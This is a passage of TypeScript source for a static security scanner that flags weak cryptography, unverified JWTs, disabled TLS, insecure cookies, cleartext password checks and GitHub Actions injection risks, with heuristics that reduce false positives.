          hits.push({ ruleId: 'BE-SCRIPT-JSON-INJECTION', node: expr });
        }
      });
    }

    if (node.type === 'CallExpression') {
      const callee = node.callee as AstNode;
      const args = node.arguments as AstNode[];
      const api = nameOf(callee.type === 'MemberExpression' ? callee.property : callee);
      if (/^create(?:Cipher|Decipher)(?:iv)?$/.test(api) && args[0]?.type === 'StringLiteral' &&
        (!api.endsWith('iv') || /^(?:des(?!-ede3-(?:cbc|gcm))|rc[24]|bf)|-ecb$/i.test(String(args[0].value)))) {
        // AES-ECB on a single block is how several device protocols are defined.
        hits.push({ ruleId: 'BE-WEAK-CIPHER', node, ...(/^aes.*-ecb$/i.test(String(args[0].value)) ? HEURISTIC : {}) });
      }
      if (api === 'createCipheriv') {
        const key = writtenDown(args[1]);
        if (key) hits.push({ ruleId: 'SEC-HARDCODED-CREDENTIAL', node: key });
        // A fixed IV is harmless when every message has its own key.
        const ownKey = /^\w+$/.test(textOf(code, args[1])) && new RegExp(`\\b${textOf(code, args[1])}\\s*=[^;\\n]*(?:random|generateKey)`, 'i').test(code);
        if (writtenDown(args[2]) && !ownKey) hits.push({ ruleId: 'BE-FIXED-IV', node });
      }
      if (
        callee.type === 'MemberExpression' && nameOf(callee.property) === 'cookie' &&
        /^(?:res|response|reply)$/.test(nameOf(callee.object)) &&
        args.length === 2 && args[0].type === 'StringLiteral' && !/^(?:''|""|null)$/.test(textOf(code, args[1])) && SESSION_COOKIE.test(String(args[0].value)) &&
        !/csrf|xsrf/i.test(String(args[0].value))
      ) {
        hits.push({ ruleId: 'BE-INSECURE-COOKIE', node });
      }
    }
  });
  return hits;
}

/**
 * An unverified decode whose result is only asked who issued the token, for whom and until when: that picks the
 * verifier or a refresh time and trusts nobody. `at` is where the call starts.
 */
export function onlyPeeksAtToken(code: string, at: number): boolean {
  let end = code.indexOf('(', at);
  for (let depth = 0; end >= 0 && end < code.length; end++) {
    if (code[end] === '(') depth++;
    else if (code[end] === ')' && --depth === 0) break;
  }
  const claim = '(?:iss|aud|exp|iat|nbf|kid)';
  const read = new RegExp(`^[?!]*(?:\\.(?:header|${claim})\\b|\\.?\\[\\s*['"]${claim}['"]\\s*\\]|\\.get\\(\\s*['"]${claim}['"])`);
  const after = code.slice(end + 1);
  if (read.test(after.replace(/^\s+as\s+[^)]*/, '').replace(/^\)+/, ''))) return true;
  const before = code.slice(Math.max(0, at - 200), at);
  const picked = /\{([\w\s,:]*)\}\s*=\s*\(*$/.exec(before)?.[1].split(',').map((k) => k.split(':')[0].trim()).filter(Boolean);
  if (picked) return picked.length > 0 && picked.every((k) => new RegExp(`^${claim}$`).test(k));
  const name = /(\w+)\s*(?::[^=\n]+)?=\s*\(*$/.exec(before)?.[1];
  if (!name) return false;
  const scope = after.split(/\n(?:[ \t]*(?:async[ \t]+)?def |\})/)[0];
  const uses = [...scope.matchAll(new RegExp(`(?<![.\\w'"])${name}\\b(?!['"])`, 'g'))];
  // Being asked whether it exists or is an object is not being trusted.
  return uses.length > 0 && uses.every((u) => read.test(scope.slice(u.index + name.length)) ||
    /(?:\bif\s*\(?|!|\bnot\s+|\btypeof\s+|\bisinstance\()\s*$/.test(scope.slice(0, u.index)));
}

/** Signing out has to work for an expired token as well. */
export function isInSignOut(code: string, at: number): boolean {
  const within = [...code.slice(0, at).matchAll(/\bfunction\s+(\w+)|\b(\w+)\s*[=:]\s*(?:async\s*)?(?:function\b|\([^)]*\)\s*=>)/g)].pop();
  return /log_?out|sign_?out|revoke/i.test(within?.[1] ?? within?.[2] ?? '');
}

// --- Python and GitHub Actions (line based) ---

const UNTRUSTED_EVENT =
  /\$\{\{\s*(?:github\.head_ref\b|github\.event\.(?:issue|pull_request|comment|review|review_comment|discussion|head_commit|commits|pages)\b[^}]*\.(?:title|body|ref|label|message|name|email|page_name)\b)/;

/** Eight characters of a UUID after `job-` or in `task_id` only keep names apart; as the whole token they can be guessed. */
function shortIdIsSecret(fn: string, line: string): boolean {
  const target = /^\s*(?:(?:const|let|var|return)\s+)?["']?([\w.]+)["']?(?:\s*:\s*\w+)?\s*(?:=|:)(?!=)/.exec(line)?.[1] ?? '';
  if (/token|secret|session|passw|otp|reset|code$|key$/i.test(target)) return true;
  return !/\{[^{}]*uuid/i.test(line) && !/^\s*["']?\w*(?:id|name|label)["']?\s*[:=]/i.test(line) && /token|secret|session|passw|otp|uuid|reset|key|code/i.test(fn);
}

/** Weak keys, short codes, unhashed password checks and timing-unsafe signature checks in JS/TS and Python. */
function cryptoLineHits(path: string, lines: string[], add: (ruleId: ExtendedRuleId, idx: number) => void): void {
  if (!/\.(?:[cm]?[jt]sx?|py)$/.test(path) || /(?:^|\/)(?:tests?|__tests__|specs?|fixtures?|mocks|examples?)\/|\.(?:test|spec)\.|(?:^|\/)test_/.test(path)) return;
  if (lines.some((l) => l.length > 2000)) return;
  const code = lines.join('\n');
  const hashes = /bcrypt|argon2|scrypt|pbkdf|createHash|createHmac|hashlib|hash_?password|password_?hash|\.compare(?:Sync)?\(|verify_?password|check_?password/i
    // A comment saying "no password hashing" is not hashing.
    .test(lines.filter((l) => !/^\s*(?:#|\/\/|\*)/.test(l)).join('\n'));
  const digests = [...code.matchAll(/\b(\w+)\s*=\s*[^=\n;]*(?:createHmac\(|hmac\.new\()/g)].map((m) => m[1]);
  const compared = digests.length ? new RegExp(`(?:[!=]==?\\s*(?:${digests.join('|')})\\b(?![.\\[(])|\\b(?:${digests.join('|')})\\s*[!=]==?(?!\\s*(?:null|undefined|None)))`) : undefined;
  let fn = '';
  lines.forEach((l, i) => {
    if (/^\s*(?:#|\/\/|\*)/.test(l)) return;
    fn = /\b(?:def|function)\s+(\w+)/.exec(l)?.[1] ?? fn;
    const size = /new\s+[Nn]odeRSA\(\s*\{\s*b\s*:\s*(\d+)|\bmodulusLength\s*:\s*(\d+)|\bRSA\.generate\(\s*(\d+)|\bgenerate_private_key\([^)]*\bkey_size\s*=\s*(\d+)/.exec(l);
    if (size && Number(size.slice(1).find(Boolean)) < 2048) add('BE-WEAK-KEY-SIZE', i);
    if (/\bgenerate_password_hash\(.*\bmethod\s*=\s*["'](?:md5|sha1|plain)\b/.test(l)) add('PY-WEAK-HASH', i);
    if (
      /(?:reset|otp|verification|recovery|confirm)\w*(?:code|token|pin)\b.*(?:randbelow\(\s*10\s*\)|randint\(\s*0\s*,\s*9\s*\)|digits).*range\(\s*[1-5]\s*\)/i.test(l) ||
      /(?:token|code|otp|pin)\w*\s*=\s*faker\.(?:random|datatype)\.number\(\s*\d{1,6}\s*\)/i.test(l) ||
      (/uuid\w*(?:\(\))?\)?(?:\.hex)?\[\s*0?\s*:\s*[1-9]\s*\]|randomUUID\(\)\.(?:slice|substring)\(\s*0\s*,\s*[1-9]\s*\)/.test(l) &&
        shortIdIsSecret(fn, l))
    ) add('BE-SHORT-SECRET', i);
    if (!hashes && (
      /\b(?:user|account|admin|member|row|record|found|existing)\w*(?:\.password|\[["']password["']\])\s*(?:===|!==|==|!=)\s*(?:[\w.]+\.)?(?:password|passwd|pwd|pass)\b/i.test(l) ||
      /\.find(?:One|_one)?\(\s*\{[^}]*["']?\bpassword["']?\s*:\s*(?:req\.body\.\w+|pass\b|pwd\b|password\b)/.test(l)
    )) add('BE-CLEARTEXT-PASSWORD', i);
    if (compared?.test(l)) add('BE-TIMING-COMPARE', i);
  });
}

/** Where the `x.decode(` call that line `i` belongs to begins. */
function decodeStart(lines: string[], i: number): number {
  const upTo = lines.slice(0, i + 1).join('\n');
  return /[\w.]*decode\($/.exec(upTo.slice(0, upTo.lastIndexOf('decode(') + 7))?.index ?? 0;
}

export function findExtendedTextHits(path: string, lines: string[]): { ruleId: ExtendedRuleId; line: number }[] {
  const hits: { ruleId: ExtendedRuleId; line: number }[] = [];
  const add = (ruleId: ExtendedRuleId, idx: number) => hits.push({ ruleId, line: idx + 1 });
  const lower = path.toLowerCase().replace(/\\/g, '/');

  if (/(?:^|\/)\.github\/workflows\/[^/]+\.ya?ml$/.test(lower)) {
    const privileged = lines.some((l) => !/^\s*#/.test(l) && /\bpull_request_target\b/.test(l));
    let blockIndent = -1;
    lines.forEach((l, i) => {
      if (/^\s*#/.test(l)) return;
      if (blockIndent >= 0 && l.trim() && l.search(/\S/) <= blockIndent) blockIndent = -1;
      const key = /^(\s*(?:-\s+)?)(?:run|script):\s*(.*)$/.exec(l);
      if (key && /^[|>]/.test(key[2])) blockIndent = key[1].length;
      else if ((key || blockIndent >= 0) && UNTRUSTED_EVENT.test(l)) add('CI-GHA-SCRIPT-INJECTION', i);
      if (privileged && /^\s*ref:.*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref)/.test(l)) {
        add('CI-GHA-PWN-REQUEST', i);
      }
    });
    return hits;
  }

  cryptoLineHits(lower, lines, add);
  if (!lower.endsWith('.py')) return hits;
  const code = lines.join('\n');
  const usesHttp = /^\s*(?:import|from)\s+(?:requests|httpx)\b/m.test(code);
  const usesJwt = /^\s*(?:import|from)\s+(?:jwt|jose)\b/m.test(code);
  lines.forEach((l, i) => {
    if (/^\s*#/.test(l)) return;
    if (
      /\bssl\._create_unverified_context\b|\bcert_reqs\s*=\s*ssl\.CERT_NONE\b(?!\s+if\b)/.test(l) ||
      (usesHttp && /(?:\b(?:requests|httpx|session|client)\.\w+\(.*\bverify\s*=\s*False\b|^\s*verify\s*=\s*False\s*[,)])/i.test(l))
    ) add('PY-TLS-DISABLED', i);
    if (/\bhashlib\.(?:md5|sha1)\([^)]*(?:passw|pwd)/i.test(l)) add('PY-WEAK-HASH', i);
    const assigned = /^\s*(?:self\.)?(\w+)\s*=(?!=)(.*)$/.exec(l);
    if (
      assigned && SECRET_NAME.test(assigned[1].replace(/_/g, '')) &&
      /(?<![\w.])random\.(?:random|randint|randrange|choice|choices|getrandbits)\(/.test(assigned[2].replace(/\b(?:length|size)\s*=\s*random\./g, ''))
    ) add('PY-INSECURE-RANDOM', i);
    if (
      usesJwt &&
      /verify_signature['"]\s*:\s*False|jwt\.decode\(.*(?:\bverify\s*=\s*False|algorithms\s*=\s*\[[^\]]*['"]none['"])/i.test(l) &&
      !onlyPeeksAtToken(code, decodeStart(lines, i))
    ) add('PY-JWT-UNVERIFIED', i);
  });
  return hits;
}
